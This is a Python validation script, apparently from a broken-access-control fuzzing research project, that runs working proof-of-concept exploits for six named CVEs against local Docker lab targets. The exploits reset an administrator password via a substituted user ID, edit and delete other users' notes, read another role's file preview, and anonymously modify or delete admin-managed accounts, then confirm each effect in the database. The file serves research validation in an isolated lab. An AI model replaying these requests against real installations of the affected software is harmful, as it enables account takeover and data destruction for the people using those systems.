#!/usr/bin/env python3
"""Clean, targeted validation for the six remaining paper-known BAC cases."""

from __future__ import annotations

import argparse
import hashlib
import json
import os
from pathlib import Path
import shutil
import subprocess
import sys
import time
from urllib.error import HTTPError
from urllib.request import Request, urlopen

from playwright.sync_api import sync_playwright


PROJECT_ROOT = Path(os.environ.get("PROJECT_ROOT", "/srv/bacfuzz/BACFuzz-Project"))
UPSTREAM_ROOT = PROJECT_ROOT / ".upstream" / "BACFuzz"
WUT_ROOT = UPSTREAM_ROOT / "WUT"
RUN_ROOT = Path(os.environ.get("RUN_ROOT", "/srv/bacfuzz/runs"))
TARGET_WAIT_ATTEMPTS = int(os.environ.get("TARGET_WAIT_ATTEMPTS", "210"))

TARGET_URLS = {
    "CVE_2023_46449": "http://localhost:8088/ample",
    "CVE_2024_55232": "http://localhost:8088/user/signin.php",
    "CVE_2024_7658": "http://localhost:8088/",
    "CVE_2024_9082": "http://localhost:8088/oews",
    "CVE_2025_3537": "http://localhost:8088/login.php",
}


def run(command: list[str], *, cwd: Path | None = None, check: bool = True) -> subprocess.CompletedProcess[str]:
    return subprocess.run(
        command,
        cwd=cwd,
        check=check,
        text=True,
        stdout=subprocess.PIPE,
        stderr=subprocess.STDOUT,
    )


def compose(target: str, *arguments: str, check: bool = True) -> subprocess.CompletedProcess[str]:
    return run(["sudo", "docker", "compose", *arguments], cwd=WUT_ROOT / target, check=check)


def stop_target(target: str) -> None:
    if (WUT_ROOT / target).is_dir():
        compose(target, "down", "--volumes", check=False)


def wait_for_http(url: str) -> int:
    for _ in range(TARGET_WAIT_ATTEMPTS):
        try:
            request = Request(url, headers={"User-Agent": "BACFuzz-validation/1.0"})
            with urlopen(request, timeout=3) as response:
                if response.status in {200, 301, 302, 303, 403}:
                    return response.status
        except HTTPError as error:
            if error.code in {301, 302, 303, 403}:
                return error.code
        except OSError:
            pass
        time.sleep(2)
    raise RuntimeError(f"target did not become ready: {url}")


def wait_for_database(target: str) -> None:
    for _ in range(TARGET_WAIT_ATTEMPTS):
        result = compose(
            target,
            "exec",
            "-T",
            "db",
            "mysql",
            "-uuser",
            "-ppassword",
            "db",
            "-Nse",
            "SELECT 1",
            check=False,
        )
        if result.returncode == 0 and result.stdout.strip().endswith("1"):
            return
        time.sleep(2)
    raise RuntimeError(f"database did not become ready: {target}")


def start_clean_target(target: str, active_target: str | None, target_log: Path) -> str:
    if active_target:
        stop_target(active_target)
    stop_target(target)
    result = compose(target, "up", "--detach", "--force-recreate", "--no-build", check=False)
    target_log.write_text(result.stdout, encoding="utf-8")
    if result.returncode != 0:
        raise RuntimeError(f"compose start failed for {target}: {result.returncode}")
    wait_for_http(TARGET_URLS[target])
    wait_for_database(target)
    return target


def database_query(target: str, query: str) -> str:
    result = compose(
        target,
        "exec",
        "-T",
        "db",
        "mysql",
        "-uuser",
        "-ppassword",
        "db",
        "-Nse",
        query,
    )
    lines = [line for line in result.stdout.splitlines() if not line.startswith("mysql: [Warning]")]
    return "\n".join(lines).strip()


def anonymous_request(url: str, data: dict[str, str] | None = None) -> tuple[int, str]:
    with sync_playwright() as playwright:
        request = playwright.request.new_context()
        try:
            response = request.post(url, form=data) if data is not None else request.get(url)
            return response.status, response.text()
        finally:
            request.dispose()


def browser_context():
    playwright = sync_playwright().start()
    browser = playwright.chromium.launch(headless=True)
    context = browser.new_context()
    return playwright, browser, context


def validate_46449(run_dir: Path) -> dict[str, object]:
    target = "CVE_2023_46449"
    before = database_query(target, "SELECT password FROM user WHERE id=1")
    staff_id = database_query(target, "SELECT id FROM user WHERE user_role='staff' LIMIT 1")
    marker = "bacfuzz46449"
    expected = hashlib.md5(marker.encode()).hexdigest()
    playwright, browser, context = browser_context()
    try:
        page = context.new_page()
        page.goto("http://localhost:8088/ample", wait_until="domcontentloaded")
        page.get_by_placeholder("Enter your username").fill("fuzzer@gmail.com")
        page.get_by_placeholder("Enter your password").fill("admin")
        page.get_by_placeholder("Enter your password").press("Enter")
        page.wait_for_load_state("domcontentloaded")
        profile = context.request.get("http://localhost:8088/ample/index.php?page=profile")
        logged_in = profile.status == 200 and "fuzzer@gmail.com" in profile.text()
        mutation = context.request.post(
            "http://localhost:8088/ample/app/action/edit_update.php",
            form={"user_id": "1", "password": marker, "c_password": marker},
        )
        mutation_text = mutation.text().strip()
        mutation_status = mutation.status
        cookies = context.cookies()
    finally:
        context.close()
        browser.close()
        playwright.stop()
    after = database_query(target, "SELECT password FROM user WHERE id=1")
    result = logged_in and mutation_text == "yes" and before != after == expected
    return {
        "case": "CVE_2023_46449",
        "kind": "BOLA",
        "actor": "Staff",
        "actor_object_id": int(staff_id),
        "target_object_id": 1,
        "operation": "POST /ample/app/action/edit_update.php",
        "permission_basis": "Staff captured the profile update for its own user ID; the replay substituted the administrator user ID.",
        "effect": "administrator password hash changed" if result else "expected password change was not observed",
        "http_status": mutation_status,
        "session_cookie_present": bool(cookies),
        "verified": result,
    }


def login_55232(context) -> tuple[bool, int]:
    response = context.request.post(
        "http://localhost:8088/user/signin.php",
        form={"emailormobnum": "john12@gmail.com", "password": "Test@123", "login": "1"},
    )
    page = context.request.get("http://localhost:8088/user/manage-notes.php")
    return bool(context.cookies()) and page.status == 200 and "Manage Notes" in page.text(), response.status


def validate_55231(run_dir: Path) -> dict[str, object]:
    target = "CVE_2024_55232"
    before = database_query(target, "SELECT CONCAT(UserID,'|',Subject) FROM tblnotes WHERE ID=4")
    owner_id = int(before.split("|", 1)[0])
    actor_id = 4
    marker = "bacfuzz55231"
    playwright, browser, context = browser_context()
    try:
        logged_in, _ = login_55232(context)
        response = context.request.post(
            "http://localhost:8088/user/edit-notes.php?editid=4",
            form={"subject": marker, "notestitle": marker, "notesdesc": marker, "submit": "Update"},
        )
        response_status = response.status
    finally:
        context.close()
        browser.close()
        playwright.stop()
    after = database_query(target, "SELECT CONCAT(UserID,'|',Subject) FROM tblnotes WHERE ID=4")
    result = logged_in and owner_id != actor_id and after == f"{owner_id}|{marker}"
    return {
        "case": "CVE_2024_55231",
        "kind": "BOLA",
        "actor": "User",
        "actor_user_id": actor_id,
        "target_owner_id": owner_id,
        "target_object_id": 4,
        "operation": "POST /user/edit-notes.php?editid=4",
        "permission_basis": "The selected note belongs to a different user.",
        "effect": "other user's note subject changed" if result else "expected note change was not observed",
        "http_status": response_status,
        "verified": result,
    }


def validate_55232(run_dir: Path) -> dict[str, object]:
    target = "CVE_2024_55232"
    owner_id = int(database_query(target, "SELECT UserID FROM tblnotes WHERE ID=4"))
    before = int(database_query(target, "SELECT COUNT(*) FROM tblnotes WHERE ID=4"))
    actor_id = 4
    playwright, browser, context = browser_context()
    try:
        logged_in, _ = login_55232(context)
        response = context.request.get("http://localhost:8088/user/manage-notes.php?delid=4")
        response_status = response.status
    finally:
        context.close()
        browser.close()
        playwright.stop()
    after = int(database_query(target, "SELECT COUNT(*) FROM tblnotes WHERE ID=4"))
    result = logged_in and owner_id != actor_id and before == 1 and after == 0
    return {
        "case": "CVE_2024_55232",
        "kind": "BOLA",
        "actor": "User",
        "actor_user_id": actor_id,
        "target_owner_id": owner_id,
        "target_object_id": 4,
        "operation": "GET /user/manage-notes.php?delid=4",
        "permission_basis": "The selected note belongs to a different user.",
        "effect": "other user's note deleted" if result else "expected note deletion was not observed",
        "http_status": response_status,
        "verified": result,
    }


def validate_7658(run_dir: Path) -> dict[str, object]:
    target = "CVE_2024_7658"
    file_row = database_query(target, "SELECT CONCAT(user_id,'|',filename) FROM tbl_files WHERE id=1")
    owner_id, filename = file_row.split("|", 1)
    actor_id = 4
    client_corpus = UPSTREAM_ROOT / "bacfuzz" / "attack_surface" / target / "Client"
    exposed_in_client_corpus = any(
        "get_preview" in path.read_text(encoding="utf-8", errors="replace")
        for path in client_corpus.glob("*.yaml")
    )
    playwright, browser, context = browser_context()
    try:
        page = context.new_page()
        page.goto("http://localhost:8088/", wait_until="domcontentloaded")
        page.get_by_label("Username / E-mail").fill("client")
        page.get_by_label("Password").fill("client123")
        page.get_by_label("Password").press("Enter")
        page.wait_for_load_state("domcontentloaded")
        logged_in = bool(context.cookies()) and "login" not in page.url.lower()
        response = context.request.get("http://localhost:8088/process.php?do=get_preview&file_id=1")
        response_status = response.status
        payload = response.json()
    finally:
        context.close()
        browser.close()
        playwright.stop()
    returned_name = payload.get("name") if isinstance(payload, dict) else None
    returned_url = payload.get("file_url") if isinstance(payload, dict) else None
    result = (
        logged_in
        and int(owner_id) != actor_id
        and not exposed_in_client_corpus
        and response_status == 200
        and returned_name == filename
        and bool(returned_url)
    )
    return {
        "case": "CVE_2024_7658",
        "kind": "BFLA",
        "actor": "Client",
        "actor_user_id": actor_id,
        "target_owner_id": int(owner_id),
        "target_object_id": 1,
        "operation": "GET /process.php?do=get_preview&file_id=1",
        "permission_basis": "The preview function was absent from the Client corpus and the file belongs to another role.",
        "effect": "preview metadata and a file URL were returned" if result else "expected preview data was not returned",
        "http_status": response_status,
        "verified": result,
    }


def validate_9082(run_dir: Path) -> dict[str, object]:
    target = "CVE_2024_9082"
    before = database_query(target, "SELECT firstname FROM users WHERE id=1")
    marker = "bacfuzz9082"
    status, _ = anonymous_request(
        "http://localhost:8088/oews/classes/Users.php?f=save",
        {"id": "1", "firstname": marker},
    )
    after = database_query(target, "SELECT firstname FROM users WHERE id=1")
    result = before != after == marker
    return {
        "case": "CVE_2024_9082",
        "kind": "BFLA",
        "actor": "Anonymous",
        "target_object_id": 1,
        "operation": "POST /oews/classes/Users.php?f=save",
        "permission_basis": "The user-management operation appears in the administrator interface and the request had no authenticated session.",
        "effect": "administrator first name changed" if result else "expected user change was not observed",
        "http_status": status,
        "verified": result,
    }


def validate_3536(run_dir: Path) -> dict[str, object]:
    target = "CVE_2025_3537"
    before = int(database_query(target, "SELECT COUNT(*) FROM users WHERE user_id=4"))
    status, _ = anonymous_request("http://localhost:8088/admin/delete-user.php?id=4")
    after = int(database_query(target, "SELECT COUNT(*) FROM users WHERE user_id=4"))
    result = before == 1 and after == 0
    return {
        "case": "CVE_2025_3536",
        "kind": "BFLA",
        "actor": "Anonymous",
        "target_object_id": 4,
        "operation": "GET /admin/delete-user.php?id=4",
        "permission_basis": "The endpoint is an administrator user-management operation and the request had no authenticated session.",
        "effect": "employee account deleted" if result else "expected account deletion was not observed",
        "http_status": status,
        "verified": result,
    }


CASES = [
    ("CVE_2023_46449", validate_46449),
    ("CVE_2024_55232", validate_55231),
    ("CVE_2024_55232", validate_55232),
    ("CVE_2024_7658", validate_7658),
    ("CVE_2024_9082", validate_9082),
    ("CVE_2025_3537", validate_3536),
]


def restore_primary(active_target: str | None, run_dir: Path) -> dict[str, object]:
    if active_target:
        stop_target(active_target)
    result = compose("CVE_2025_0802", "up", "--detach", "--force-recreate", "--no-build", check=False)
    (run_dir / "restore-primary.log").write_text(result.stdout, encoding="utf-8")
    status = wait_for_http("http://localhost:8088/") if result.returncode == 0 else 0
    return {"target": "CVE_2025_0802", "http_status": status}


def main() -> int:
    parser = argparse.ArgumentParser()
    parser.add_argument("--output", type=Path)
    parser.add_argument("--case", choices=[validator.__name__.removeprefix("validate_") for _, validator in CASES])
    args = parser.parse_args()
    timestamp = time.strftime("%Y%m%dT%H%M%SZ", time.gmtime())
    run_dir = RUN_ROOT / f"remaining-paper-validation-{timestamp}"
    run_dir.mkdir(parents=True, exist_ok=False)
    (RUN_ROOT / "current-remaining-paper-validation.txt").write_text(str(run_dir) + "\n", encoding="utf-8")
    active_target: str | None = None
    results: list[dict[str, object]] = []
    restoration: dict[str, object] = {}

    metadata = {
        "timestamp_utc": timestamp,
        "project_revision": run(["git", "rev-parse", "HEAD"], cwd=PROJECT_ROOT).stdout.strip(),
        "upstream_revision": run(["git", "rev-parse", "HEAD"], cwd=UPSTREAM_ROOT).stdout.strip(),
        "python": sys.version.split()[0],
        "docker": run(["sudo", "docker", "--version"]).stdout.strip(),
    }

    stop_target("CVE_2025_0802")
    try:
        selected_cases = [
            (target, validator)
            for target, validator in CASES
            if args.case is None or validator.__name__.removeprefix("validate_") == args.case
        ]
        for index, (target, validator) in enumerate(selected_cases, start=1):
            case_name = validator.__name__.removeprefix("validate_")
            target_log = run_dir / f"{index:02d}-{case_name}-target.log"
            try:
                active_target = start_clean_target(target, active_target, target_log)
                case_result = validator(run_dir)
            except Exception as error:  # Preserve later cases and the exact blocker.
                case_result = {
                    "case": case_name,
                    "target": target,
                    "verified": False,
                    "error": f"{type(error).__name__}: {error}",
                }
            results.append(case_result)
            (run_dir / "results-live.json").write_text(
                json.dumps(results, indent=2, sort_keys=True) + "\n", encoding="utf-8"
            )
    finally:
        restoration = restore_primary(active_target, run_dir)

    summary = {
        "scope": "clean targeted validation of the six remaining paper-known cases",
        "metadata": metadata,
        "results": results,
        "verified_count": sum(bool(result.get("verified")) for result in results),
        "restoration": restoration,
        "private_run_directory": str(run_dir),
        "claim_boundary": "Only entries with verified=true have the requested permission and effect evidence.",
    }
    output = args.output or (run_dir / "summary.json")
    output.write_text(json.dumps(summary, indent=2, sort_keys=True) + "\n", encoding="utf-8")
    shutil.copy2(output, run_dir / "summary.json") if output != run_dir / "summary.json" else None
    run(["chmod", "-R", "g+rwX", str(run_dir)], check=False)
    print(json.dumps(summary, indent=2, sort_keys=True))
    return 0 if summary["verified_count"] == len(selected_cases) else 2


if __name__ == "__main__":
    raise SystemExit(main())
